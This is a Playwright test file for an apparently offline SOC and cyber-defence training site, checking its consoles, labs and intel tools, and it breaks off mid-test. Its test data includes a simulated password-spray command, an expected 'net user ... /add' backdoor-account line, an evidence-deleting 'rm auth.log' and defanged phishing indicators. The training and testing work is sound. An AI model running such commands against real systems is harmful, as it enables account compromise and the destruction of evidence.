/**
 * Browser smoke tests on the built site (dist/):
 *  - file://  : the site opened by double-click on a computer, no server, no network
 *  - http + base path + offline : GitHub Pages style; after one online visit the service worker serves
 *    the app with the network switched off (how it runs offline on a phone / installed PWA)
 */
import { test, expect, type Page } from "@playwright/test";
import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { pathToFileURL } from "node:url";

const DIST = path.resolve(import.meta.dirname, "../../dist");
const FILE = pathToFileURL(DIST).href + "/";
const BASE = "/cyber-defense-academy-framework/";

function trackErrors(page: Page) {
  const errors: string[] = [];
  page.on("pageerror", e => errors.push(String(e.message || e)));
  page.on("console", m => { if (m.type() === "error" && !/favicon|net::ERR_INTERNET_DISCONNECTED|Failed to load resource/.test(m.text())) errors.push(m.text()); });
  return errors;
}

const PAGES = ["index.html", "index.html#/m/10/18/1/3", "index.html#/m/10/20", "investigations.html", "investigations.html#tip/mitre", "investigations.html#kb-tools",
  "investigations.html#c-PA027", "investigations.html#sim", "workbench.html", "grc_lab.html", "study.html", "specialist.html", "foundations.html", "labs.html", "routes.html",
  "path.html", "glossary.html", "commands.html#c-lin-ps", "challenges.html#w1-s09", "offline.html", "cases.html", "casefile/copper-gate.html"];

test.describe("file:// (computer, no server)", () => {
  for (const p of PAGES) {
    test(`loads ${p} with no errors`, async ({ page }) => {
      const errors = trackErrors(page);
      await page.goto(FILE + p);
      await page.waitForTimeout(1200);
      expect(errors).toEqual([]);
      const w = await page.evaluate(() => document.documentElement.scrollWidth);
      expect(w, "no horizontal scroll").toBeLessThanOrEqual(page.viewportSize()!.width + 1);
    });
  }

  test("real routes forward: SOC routes land in SentinelDesk, practice routes in the Practice app", async ({ page }) => {
    await page.goto(FILE + "casedesk/tip/mitre.html");
    await page.waitForURL(/practice\.html#ti$/);
    await page.goto(FILE + "casedesk/cases/PA027.html");
    await page.waitForURL(/practice\.html#case\/CD%23PA027$/);
    await page.goto(FILE + "practice/m/10/18.html");
    await page.waitForURL(/index\.html#\/m\/10\/18(\/1\/1)?$/); // the Practice app opens set 1 of the session itself
  });

  test("route index island hydrates and filters (Preact as a classic script)", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "routes.html");
    const input = page.getByLabel("Search pages");
    await input.fill("PA027");
    await expect(page.locator(".ri-count")).toHaveText(/^1 result$/);
    await expect(page.locator(".ri a", { hasText: "PA027" })).toHaveCount(1);
    expect(errors).toEqual([]);
  });

  test("simulator: start a scenario, run a search with the TypeScript query engine, open the report", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "investigations.html?classic=1#lab");
    await page.waitForTimeout(800);
    expect(await page.evaluate(() => typeof (window as any).QE?.run === "function" && typeof (window as any).CDA?.grading?.simScore === "function")).toBe(true);
    const r = await page.evaluate(() => { const QE = (window as any).QE; QE.load((window as any).LAB?.sim?.scenarios?.[0]?.estate ?? JSON.parse(document.getElementById("dataL")!.textContent!).sim.scenarios[0].estate); return QE.run("index=* | stats count by index"); });
    expect(r.ok).toBe(true);
    expect(errors).toEqual([]);
  });

  test("header analyser in the knowledge base uses the TypeScript module", async ({ page }) => {
    await page.goto(FILE + "investigations.html#kb-tools");
    const v = await page.evaluate(() => (window as any).CDA.header.hdrAnalyse('From: "CEO" <ceo@gmail.com>\nReply-To: x@pay.example\nAuthentication-Results: spf=fail; dmarc=fail', "corp.example").verdict[0]);
    expect(v).toBe("bad");
  });
});

test.describe("http + base path + offline (GitHub Pages / phone)", () => {
  let server: http.Server; let origin = "";
  test.beforeAll(async () => {
    const types: Record<string, string> = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".webmanifest": "application/manifest+json", ".svg": "image/svg+xml", ".woff2": "font/woff2", ".png": "image/png", ".webp": "image/webp" };
    server = http.createServer((req, res) => {
      let u = decodeURIComponent(new URL(req.url!, "http://x").pathname);
      if (!u.startsWith(BASE)) { res.writeHead(404).end(); return; }
      let f = path.join(DIST, u.slice(BASE.length) || "index.html");
      if (fs.existsSync(f) && fs.statSync(f).isDirectory()) f = path.join(f, "index.html");
      if (!fs.existsSync(f) && fs.existsSync(f + ".html")) f += ".html";
      if (!fs.existsSync(f)) { res.writeHead(404).end(); return; }
      res.writeHead(200, { "content-type": types[path.extname(f)] || "application/octet-stream" }).end(fs.readFileSync(f));
    });
    await new Promise<void>(r => server.listen(0, "127.0.0.1", r));
    origin = `http://127.0.0.1:${(server.address() as any).port}`;
  });
  test.afterAll(() => server.close());

  test("works online under the base path, then fully offline from the service worker", async ({ page, context }) => {
    const errors = trackErrors(page);
    await page.goto(origin + BASE + "index.html");
    await page.evaluate(async () => { await navigator.serviceWorker.ready; });
    /* the first visit saves a small shell; the rest of the site follows in the background */
    await expect.poll(() => page.evaluate(async () => { const k = (await caches.keys()).find(x => x.startsWith("soc-practice-shell-")); if (!k) return -1; const c = await caches.open(k), m = await c.match("__files.json"); if (!m) return -1; const have = new Set((await c.keys()).map(r => r.url)); return Object.keys(await m.json()).filter(f => !have.has(new URL(f, location.href).href)).length; }), { timeout: 60_000 }).toBe(0);
    await page.goto(origin + BASE + "routes.html"); // visit once online (runtime-cached like any page)
    await page.goto(origin + BASE + "casedesk/tip/mitre"); // extension-less URL, as GitHub Pages serves it
    await page.waitForURL(/practice\.html#ti$/);
    await context.setOffline(true);
    for (const p of ["index.html", "index.html#/m/10/18", "practice.html", "qbank.html", "investigations.html?classic=1#lab", "workbench.html", "grc_lab.html", "study.html", "routes.html", "cmdb.html", "cmdb/inventory.html", "cmdb/coverage.html", "path.html", "glossary.html", "commands.html", "challenges.html#w1-s09"]) {
      const res = await page.goto(origin + BASE + p);
      expect(res?.ok() ?? true, `offline ${p}`).toBeTruthy();
      await page.waitForTimeout(600);
      expect(await page.evaluate(() => document.body.innerText.length), `offline ${p} has content`).toBeGreaterThan(200);
    }
    expect(errors).toEqual([]);
    await context.setOffline(false);
  });
});

test.describe("Phase 2: company model pages (file://)", () => {
  test("entity page: overview, relationships graph, timeline, notes persist", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "entity/host/host-ws-fin-05.html");
    await expect(page.locator("h1")).toHaveText("WS-FIN-05");
    await page.click('a[href="#relationships"]');
    await expect(page.locator("svg.eg")).toBeVisible();
    await page.click('a[href="#notes"]');
    await page.fill("textarea.notes", "checked with W. Ali");
    await page.waitForTimeout(500);
    await page.reload();
    await page.click('a[href="#notes"]');
    await expect(page.locator("textarea.notes")).toHaveValue("checked with W. Ali");
    expect(errors).toEqual([]);
  });

  test("person page shows the alerts and cases of their accounts and devices", async ({ page }) => {
    await page.goto(FILE + "entity/person/per-a-helmy.html#records");
    await expect(page.locator("#records li").first()).toBeVisible();
  });

  test("global search finds entities of every kind", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "entities.html");
    await page.getByLabel("Search entities").fill("CHG-4471");
    await expect(page.locator(".es-r a").first()).toContainText("CHG-4471");
    await page.getByLabel("Search entities").fill("203.0.113.71");
    await expect(page.locator(".es-r a").first()).toContainText("203.0.113.71");
    expect(errors).toEqual([]);
  });

  test("CaseDesk shows the case's company entities and links to their pages", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "practice.html#case/" + encodeURIComponent("CD#PA027"));
    const link = page.locator("details.px-panel a[href*='entity/']").first();
    await expect(link).toBeVisible({ timeout: 20_000 });
    const label = (await link.textContent())!.trim();
    await link.click();
    await expect(page.locator("h1")).toHaveText(label);
    expect(errors).toEqual([]);
  });

  test("company profile shows the company clock", async ({ page }) => {
    await page.goto(FILE + "company.html");
    await expect(page.locator("#clock")).toContainText("company time");
  });
});

test.describe("Phase 3: CMDB (file://)", () => {
  const CMDB = ["cmdb.html", "cmdb/inventory.html", "cmdb/coverage.html", "cmdb/dashboards.html", "cmdb/risk.html", "cmdb/vulnerabilities.html", "cmdb/dependencies.html", "cmdb/network.html", "cmdb/cloud.html", "cmdb/identity.html", "cmdb/data.html", "cmdb/tooling.html"];
  for (const p of CMDB) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await expect(page.locator("nav.cn a[aria-current=page]")).toHaveCount(1);
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways (wide tables scroll inside their box)").toBeLessThanOrEqual(w[1] + 1);
  });

  test("inventory: deep-link filter, search, sort, export CSV", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "cmdb/inventory.html#edr=missing");
    await expect(page.locator(".ct-n")).toContainText(/^4 of \d+ assets/);
    await expect(page.locator(".ct-t tbody tr")).toHaveCount(4);
    await page.getByRole("button", { name: "Reset" }).click();
    await page.fill(".ct-bar input[type=search]", "SRV-FILE-01");
    await expect(page.locator(".ct-t tbody tr").first()).toContainText("SRV-FILE-01");
    await page.getByRole("button", { name: "Reset" }).click();
    await page.locator("th button", { hasText: "Risk" }).click(); // risk was descending by default → now ascending
    const first = Number(await page.locator(".ct-t tbody tr:first-child td:last-child").innerText());
    const last = Number(await page.locator(".ct-t tbody tr:nth-child(50) td:last-child").innerText());
    expect(first).toBeLessThanOrEqual(last);
    const [dl] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Export CSV" }).click()]);
    const csv = fs.readFileSync(await dl.path(), "utf8");
    expect(csv.split("\r\n")[0]).toMatch(/^id,name,type,cls,sub,owner/);
    expect(csv.split("\r\n").filter(Boolean).length).toBeGreaterThan(400);
    expect(errors).toEqual([]);
  });

  test("inventory: import validates, previews and applies a local overlay", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "cmdb/inventory.html#q=SRV-FILE-01");
    const csv = "id,criticality,lifecycle,owner\r\nhost-srv-file-01,critical,maintenance,per-a-helmy\r\nhost-dc-01,urgent,,\r\nhost-nope-99,low,,\r\n";
    await page.setInputFiles(".ct-file input", { name: "edit.csv", mimeType: "text/csv", buffer: Buffer.from(csv) });
    const dlg = page.locator(".ct-imp");
    await expect(dlg).toContainText("2 valid changes");
    await expect(dlg).toContainText("criticality 'urgent' is not one of");
    await expect(dlg).toContainText("1 unknown IDs");
    await page.getByRole("button", { name: /Apply 2 changes/ }).click();
    await expect(page.locator(".ct-t tbody tr").first()).toContainText("✎");
    await expect(page.locator(".ct-t tbody tr").first()).toContainText("maintenance");
    await page.reload();
    await expect(page.locator(".ct-t tbody tr").first()).toContainText("✎"); // overlay persisted in this browser
    await page.getByRole("button", { name: /Clear local overlay/ }).click();
    await expect(page.locator(".ct-t tbody tr").first()).not.toContainText("✎");
    expect(errors).toEqual([]);
  });

  test("an asset page shows its CMDB record, risk and log sources; a log-source page lists its reporters", async ({ page }) => {
    await page.goto(FILE + "entity/host/host-prx-hq-01.html");
    await expect(page.locator(".cmdb")).toContainText("Web proxy log");
    await expect(page.locator(".cmdb .band")).toHaveText(/^\d+$/);
    await page.goto(FILE + "entity/cve/cve-2021-44228.html");
    await expect(page.locator("h1")).toContainText("CVE-2021-44228");
    await page.goto(FILE + "cmdb/coverage.html");
    await expect(page.locator(".hm-col")).toHaveCount(15);
  });
});

test.describe("Phase 4: case & alert summaries (file://)", () => {
  const SAMPLE = ["PA027", "N04", "FR01", "MS07", "S02", "QN05", "DE01"];
  test("every sampled case shows its generated summary in SentinelDesk", async ({ page }) => {
    const errors = trackErrors(page);
    for (const id of SAMPLE) {
      await page.goto(FILE + "practice.html#case/" + encodeURIComponent("CD#" + id));
      const sb = page.locator("details.px-panel", { hasText: "Case summary" });
      await expect(sb).toBeVisible({ timeout: 20_000 });
      await expect(sb).toContainText("Next steps");
    }
    expect(errors).toEqual([]);
  });

  test("a simulator alert shows its summary in its case", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "practice.html#case/" + encodeURIComponent("S1#8101"));
    await expect(page.locator("details.px-panel", { hasText: "Case summary" })).toContainText("Who", { timeout: 20_000 });
    expect(errors).toEqual([]);
  });

  test("closing a case scores the playbook, the verdict and the learner's own summary", async ({ page }) => {
    await page.goto(FILE + "practice.html#case/" + encodeURIComponent("CD#PA027"));
    await expect(page.locator("details.px-panel", { hasText: "Case summary" })).toBeVisible({ timeout: 20_000 });
    await page.getByRole("button", { name: "Take ownership" }).first().click();
    await page.locator(".px-steps li button").filter({ hasText: "Analyst note" }).click();
    await page.getByLabel("Analyst note").fill("True positive: Y. Kareem gave her password to corp-sso-verify.example at 10:51 via MAIL-GW; sign-in from 203.0.113.172. Reset password, revoke sessions, escalate.");
    await page.locator(".px-steps li button").filter({ hasText: "Close alert" }).click();
    await page.locator(".px-opts label", { hasText: "True Positive" }).click();
    await page.locator("button.px-btn.pri", { hasText: "Close alert" }).click();
    await expect(page.locator(".px-verdict")).toBeVisible();
    await expect(page.locator(".px-sum")).toContainText("/100");
    await page.reload();
    await expect(page.locator(".px-sum")).toContainText("/100");
  });
});


test.describe("Phase 5: detection library (file://)", () => {
  for (const p of ["detections.html", "detections/catalog.html", "detections/tests.html", "detections/editor.html", "detections/rule/det-001.html", "detections/rule/det-028.html"]) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await expect(page.locator("h1")).toHaveCount(1);
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
  });

  test("library: filters rules, precision hidden until the spoiler toggle", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "detections.html");
    const rows = page.locator("#rules-table tr[data-row]");
    const all = await rows.count();
    expect(all).toBeGreaterThanOrEqual(30);
    await page.getByLabel("Search rules").fill("kerberos");
    expect(await page.locator("#rules-table tr[data-row]:visible").count()).toBeLessThan(all);
    await expect(page.locator("#rules-table")).not.toHaveClass(/show-sp/);
    await page.locator("[data-spoiler=rules]").check();
    await expect(page.locator("#rules-table")).toHaveClass(/show-sp/);
    await expect(page.locator(".heat section").first()).toBeVisible();
    expect(errors).toEqual([]);
  });

  test("catalogue: backlog filter and on-demand ADS", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "detections/catalog.html");
    await page.getByLabel("Implemented").selectOption("no");
    const first = page.locator("#cat-table tr[data-row]:visible").first();
    await first.locator("[data-ads]").click();
    await expect(page.locator("#ads-body dl.ads dt").first()).toHaveText("Goal");
    expect(errors).toEqual([]);
  });

  test("editor: backtest a library rule, see quality, save a versioned draft, diff", async ({ page }) => {
    test.setTimeout(180_000);
    const errors = trackErrors(page);
    await page.goto(FILE + "detections/editor.html#det-002");
    await expect(page.getByLabel("Rule YAML")).toHaveValue(/id: det-002/);
    await page.getByRole("button", { name: "Backtest & score" }).click();
    await expect(page.getByRole("heading", { name: /^Quality \d+\/100$/ })).toBeVisible({ timeout: 120_000 });
    await expect(page.getByText("Lint clean", { exact: false }).first()).toBeVisible();
    await expect(page.getByRole("heading", { name: "Promotion gate" })).toBeVisible();
    await page.getByRole("button", { name: "Save draft" }).click();
    await expect(page.getByText(/Saved version 1/)).toBeVisible();
    await page.getByLabel("Rule YAML").fill((await page.getByLabel("Rule YAML").inputValue()).replace("version: ", "version: 9\n# tuned\nx_old_version: "));
    await page.getByRole("button", { name: "Diff vs editor" }).click();
    await expect(page.locator("pre.diff .add").first()).toBeVisible();
    const saved = await page.evaluate(() => JSON.parse(localStorage.getItem("soc-det-drafts") || "{}"));
    expect(saved.rules["det-002"].length).toBe(1);
    // a broken rule is caught by Validate
    await page.getByLabel("Rule YAML").fill("id: det-901\ntitle: t\nstatus: draft\nowner: x\nversion: 1\nlogsource: { product: windows, category: process_creation }\ndetection:\n  sel:\n    NoSuchField: x\n  condition: sel and other\n");
    await page.getByRole("button", { name: "Validate" }).click();
    await expect(page.getByText("field 'NoSuchField' does not exist in Sysmon")).toBeVisible();
    await expect(page.getByText("condition uses unknown selection 'other'")).toBeVisible();
    expect(errors).toEqual([]);
  });
});

test.describe("Phase 6: threat intelligence platform (file://)", () => {
  for (const p of ["tip.html", "tip/indicators.html", "tip/indicator.html#ioc-ip-203-0-113-94", "tip/actors.html", "tip/reports.html", "tip/feeds.html"]) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await page.waitForTimeout(300);
    await expect(page.locator("nav.cn a").first()).toBeVisible();
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
  });

  test("bulk lookup understands defanged text and explains unknowns", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "tip.html");
    await page.getByLabel("Indicators to look up").fill("callback to 203.0.113[.]94 and hxxps://m365-account-alerts[.]example/renew\nnothing-here-zz.example");
    await expect(page.locator("#lookup-table tr")).toHaveCount(4);
    await expect(page.locator("#lookup-table")).toContainText("malicious");
    await expect(page.locator("#lookup-table")).toContainText("its host");
    await expect(page.locator("#lookup-table")).toContainText("unknown, not clean");
    expect(errors).toEqual([]);
  });

  test("indicators: filter by deep link, watch, export STIX, draft a rule into the editor", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "tip/indicators.html#type=domain&sighted=yes&verdict=malicious&status=active");
    await expect(page.locator("#tip-table tr[data-row]").first()).toBeVisible();
    await page.locator("#tip-table tr[data-row] input[type=checkbox]").first().check();
    await page.getByRole("button", { name: "Watch", exact: true }).click();
    expect(Object.keys((await page.evaluate(() => JSON.parse(localStorage.getItem("soc-tip") || "{}"))).watch).length).toBe(1);
    const [dl] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Export STIX 2.1" }).click()]);
    const b = JSON.parse(fs.readFileSync(await dl.path(), "utf8"));
    expect(b.type).toBe("bundle"); expect(b.objects.some((o: any) => o.type === "indicator")).toBe(true);
    await page.getByRole("button", { name: "Suggest a detection rule" }).click();
    await page.waitForURL(/detections\/editor\.html#det-9\d\d$/);
    await expect(page.getByLabel("Rule YAML")).toHaveValue(/logsource: \{ category: dns \}/);
    expect(errors).toEqual([]);
  });

  test("import a MISP file: preview with deduplication, then the indicators appear as imported", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "tip/indicators.html");
    const misp = { Event: { info: "t", Attribute: [{ type: "domain", value: "brand-new-zz.example", to_ids: true }, { type: "ip-dst", value: "203.0.113.94" }, { type: "nonsense", value: "x" }] } };
    await page.locator("input[type=file]").setInputFiles({ name: "feed.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(misp)) });
    await expect(page.getByText(/Import preview: 1 new indicator\(s\), 1 already in the TIP/)).toBeVisible();
    await page.getByRole("button", { name: "Add to my TIP" }).click();
    await page.getByLabel("Origin").selectOption("imported");
    await expect(page.locator("#tip-table tr[data-row]")).toHaveCount(1);
    expect(errors).toEqual([]);
  });

  test("indicator page shows enrichment and real log rows; feeds page ingests a batch", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "tip/indicator.html#ioc-ip-203-0-113-94");
    await expect(page.getByText("url=http://203.0.113.94/t.txt").first()).toBeVisible();
    const dom = await page.evaluate(() => (window as any).CDA_TIP.intel.find((i: any) => i.type === "domain").id);
    await page.goto(FILE + "tip/indicator.html#" + dom);
    await expect(page.getByRole("heading", { name: "Passive DNS" })).toBeVisible();
    await page.goto(FILE + "tip/feeds.html");
    await page.getByRole("button", { name: /Ingest week 1 of/ }).click();
    await expect(page.locator("#ingest-table tr").nth(1)).toBeVisible();
    expect(errors).toEqual([]);
  });
});

test.describe("Phase 7: SOC consoles (file://)", () => {
  for (const p of ["soc.html", "soc/dashboards.html", "soc/dashboards.html#view=manager", "soc/dashboards.html#view=executive", "soc/dashboards.html#view=wall", "soc/edr.html", "soc/edr.html#host-ws-fin-04", "soc/identity.html", "soc/network.html", "soc/email.html", "soc/itsm.html", "soc/soar.html"]) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await page.waitForTimeout(700);
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
  });

  test("actions flow across consoles: close → manager metrics → ITSM incident; block → blocklist with matching rows; isolate → executive", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "soc/dashboards.html#scenario=S4");
    const first = page.locator("#alert-table tr[data-row]").first();
    await first.getByRole("button", { name: "Take" }).click();
    await first.locator("select").selectOption("TP");
    await page.getByRole("tab", { name: "Manager" }).click();
    await expect(page.locator(".kpi", { hasText: "Verdict accuracy" })).toContainText("%");
    await page.goto(FILE + "soc/itsm.html");
    await page.getByRole("button", { name: /Raise INC for S4#/ }).first().click();
    await expect(page.locator("#inc-table")).toContainText("INC-9001");
    await page.goto(FILE + "soc/network.html");
    await page.getByRole("tab", { name: "Web proxy" }).click();
    await page.locator("table.log").getByRole("button", { name: "Block" }).first().click();
    await page.getByRole("tab", { name: /Blocklist/ }).click();
    await expect(page.locator("#block-table td.n").first()).not.toHaveText("0 — matches nothing: check the value");
    await page.goto(FILE + "soc/edr.html#host-ws-fin-04");
    page.once("dialog", d => d.accept());
    await page.getByRole("button", { name: "Isolate device" }).click();
    await expect(page.getByText("isolated by")).toBeVisible();
    await page.goto(FILE + "soc/dashboards.html#view=executive");
    await expect(page.locator(".kpi", { hasText: "Isolated now" })).toContainText("1");
    await page.goto(FILE + "soc/soar.html");
    await expect(page.locator("#audit-table tr")).toHaveCount(6); // header + take, close, incident, block, isolate
    expect(errors).toEqual([]);
  });

  test("SOAR approval gate runs containment and rolls it back", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "soc/soar.html#S4#8404");
    const gate = page.locator("ol.pb li").filter({ has: page.getByRole("button", { name: "Approve" }) }).first();
    await gate.getByRole("button", { name: "Approve" }).click();
    await expect(page.locator("ol.pb li.done").first()).toBeVisible();
    const rb = page.getByRole("button", { name: "Roll back" });
    if (await rb.count()) { await rb.first().click(); await expect(page.locator("#audit-table")).toContainText("rolled back"); }
    expect(errors).toEqual([]);
  });

  test("identity: conditional-access failures drill down to the sign-ins", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "soc/identity.html");
    await page.getByRole("tab", { name: "Conditional access" }).click();
    await page.locator("#ca-table tr", { hasText: "CA-04" }).locator("button").last().click();
    await expect(page.locator("#signin-table tr").nth(1)).toContainText("high");
    expect(errors).toEqual([]);
  });
});

test.describe("Phase 8: VMs and labs (file://)", () => {
  for (const p of ["vm/windows.html", "vm/linux.html", "vm/labs.html", "vm/labs.html#L06", "vm/labs.html#D1"]) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await page.waitForTimeout(1200);
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
  });

  test("Windows VM: Event Viewer XML, PowerShell, evidence and a graded task persist", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "vm/windows.html#host-ws-ops-02");
    await page.locator("#ev-table tr").nth(1).click();
    await expect(page.locator("pre.xml")).toContainText("<EventID>");
    await page.getByRole("button", { name: "+ evidence" }).first().click();
    await page.getByRole("tab", { name: "PowerShell" }).click();
    await page.getByLabel("Command").fill("Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625} | Measure-Object");
    await page.getByLabel("Command").press("Enter");
    const count = (await page.locator(".term pre").last().textContent())!.match(/Count : (\d+)/)![1];
    await page.getByLabel(/How many failed logons/).fill(count);
    await expect(page.locator(".side .ok").first()).toBeVisible();
    await page.reload();
    await expect(page.getByLabel(/How many failed logons/)).toHaveValue(count);
    expect(errors).toEqual([]);
  });

  test("Linux VM: pipes work and the top failing IP answers the task", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "vm/linux.html#host-lnx-web-02");
    const cmd = page.getByLabel("Command");
    await cmd.fill("grep -c 'Failed password\\|Invalid user' auth.log"); await cmd.press("Enter");
    await expect(page.locator(".term pre").last()).toHaveText(/^\d+$/);
    await cmd.fill("rm auth.log"); await cmd.press("Enter");
    await expect(page.locator(".term pre").last()).toContainText("do not change evidence");
    expect(errors).toEqual([]);
  });

  test("Labs: run a purple lab, answer the findings, see the model answer", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "vm/labs.html#L02");
    const cmd = page.getByLabel("Command");
    await cmd.fill("spray --users users.txt --password 'Spring2027!' --delay 30"); await cmd.press("Enter");
    await expect(page.locator(".term pre").last()).toContainText("k.nabil");
    await page.getByLabel(/Which account's password/).fill("k.nabil");
    await page.getByLabel(/distinguishes a spray/).fill("one password against many distinct users");
    await expect(page.getByText("Model answer")).toBeVisible();
    expect(errors).toEqual([]);
  });
});

test.describe("Phase 9: GRC workspace (file://)", () => {
  for (const p of ["grc.html", "grc/controls.html", "grc/risks.html", "grc/governance.html", "grc/vendors.html", "grc/privacy.html", "grc/resilience.html", "grc/exercises.html"]) test(`loads ${p} with no errors`, async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + p);
    await page.waitForTimeout(300);
    expect(errors).toEqual([]);
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
  });

  test("breach clock computes deadlines; exercises score and persist", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "grc/privacy.html");
    await page.locator("#bAware").fill("2027-04-15T10:00");
    await expect(page.locator("#breach-table")).toContainText("2027-04-18 10:00 UTC");
    await page.goto(FILE + "grc/exercises.html");
    await page.getByLabel("Risk statement").fill("Because finance pays suppliers from email without a call-back, an attacker could cause a fraudulent payment leading to financial loss. Likelihood 4, impact 4. Owner: CFO, mitigate with verification.");
    await page.locator(".ex[data-kind=risk] button").click();
    await expect(page.locator(".ex[data-kind=risk] .score")).toContainText("/100");
    await page.reload();
    await expect(page.getByLabel("Risk statement")).toHaveValue(/fraudulent payment/);
    expect(errors).toEqual([]);
  });

  test("incidents confirmed in the SOC consoles raise residual risk", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "grc/risks.html");
    const ks = await page.evaluate(() => Object.entries(JSON.parse(document.getElementById("risk-live")!.dataset.alerts!)).filter(([, v]: any) => v.includes("svc-files")).map(([k]) => k).slice(0, 6));
    expect(ks.length).toBeGreaterThan(2);
    await page.evaluate(ks => localStorage.setItem("soc-actions", JSON.stringify(ks.map((k: string, i: number) => ({ id: "t" + i, t: i, by: "t", kind: "close", target: k, verdict: "TP" })))), ks);
    await page.reload();
    await expect(page.locator('tr[data-risk="risk-ransomware"] .inc')).toContainText("incident(s) you confirmed");
    expect(errors).toEqual([]);
  });
});

test.describe("SOC practice range (Phase 10b)", () => {
  test("queue → ownership → playbook → close → case report, with no errors", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "practice.html#monitoring");
    await page.getByLabel("Search alerts").fill("105302");
    await page.getByRole("button", { name: "Take ownership of 105302" }).click();
    await page.goto(FILE + "practice.html#case/" + encodeURIComponent("S53#105302"));
    const pick = async (t: string) => { await page.locator(".px-opts label", { hasText: t }).first().click(); await page.getByRole("button", { name: "Next" }).click(); };
    for (const t of ["Link", "Malicious", "Yes", "No", "No"]) await pick(t);
    await page.getByLabel("Artifacts, one per line").fill("assessment-portal-hire[.]example");
    await page.getByRole("button", { name: "Next" }).click();
    await page.getByLabel("Analyst note").fill("Fake hiring lure from a free-mail sender; not clicked; deleted.");
    await page.getByRole("button", { name: "Next" }).click();
    await page.locator(".px-opts label", { hasText: "True Positive" }).click();
    await page.locator("button.px-btn.pri", { hasText: "Close alert" }).click();
    await expect(page.locator(".px-verdict")).toContainText("Correct");
    await page.goto(FILE + "practice.html#reports");
    await expect(page.locator(".px-t")).toContainText("Recruitment lure");
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
    expect(errors).toEqual([]);
  });

  test("SIEM, EDR tabs, email gateway, intel and sandbox load offline", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "practice.html#logs/" + encodeURIComponent("index=sysmon Computer=SRV-APP-07"));
    await expect(page.locator(".spl-status")).toContainText("7 events");
    await page.goto(FILE + "practice.html#endpoint/WS-HR-04");
    for (const t of ["Processes", "Network Action", "Terminal History", "Browser History"]) await expect(page.locator(".edr-tabs")).toContainText(t);
    await page.locator(".edr-tabs button", { hasText: "Terminal History" }).click();
    await expect(page.locator(".edr-t")).toContainText("net user helpdesk.bk /add");
    await page.goto(FILE + "practice.html#email/" + encodeURIComponent("S53:m1"));
    await expect(page.locator(".mail-body")).toContainText("Windows 11 Pro");
    await page.goto(FILE + "practice.html#ti/" + encodeURIComponent("cdn-sync-telemetry.example"));
    await expect(page.locator(".px-t")).toContainText("cdn-sync-telemetry.example");
    await page.goto(FILE + "practice.html#sandbox/EDR-Freeze");
    await expect(page.locator(".sb-rep")).toContainText("WerFaultSecure");
    const w = await page.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
    expect(w[0], "page itself does not scroll sideways").toBeLessThanOrEqual(w[1] + 1);
    expect(errors).toEqual([]);
  });
});

test("unified platform: a CaseDesk case is worked in SentinelDesk with its evidence (Phase 10c)", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto(FILE + "practice.html#case/" + encodeURIComponent("CD#E06"));
  await expect(page.locator(".px-case")).toContainText("Raw evidence");
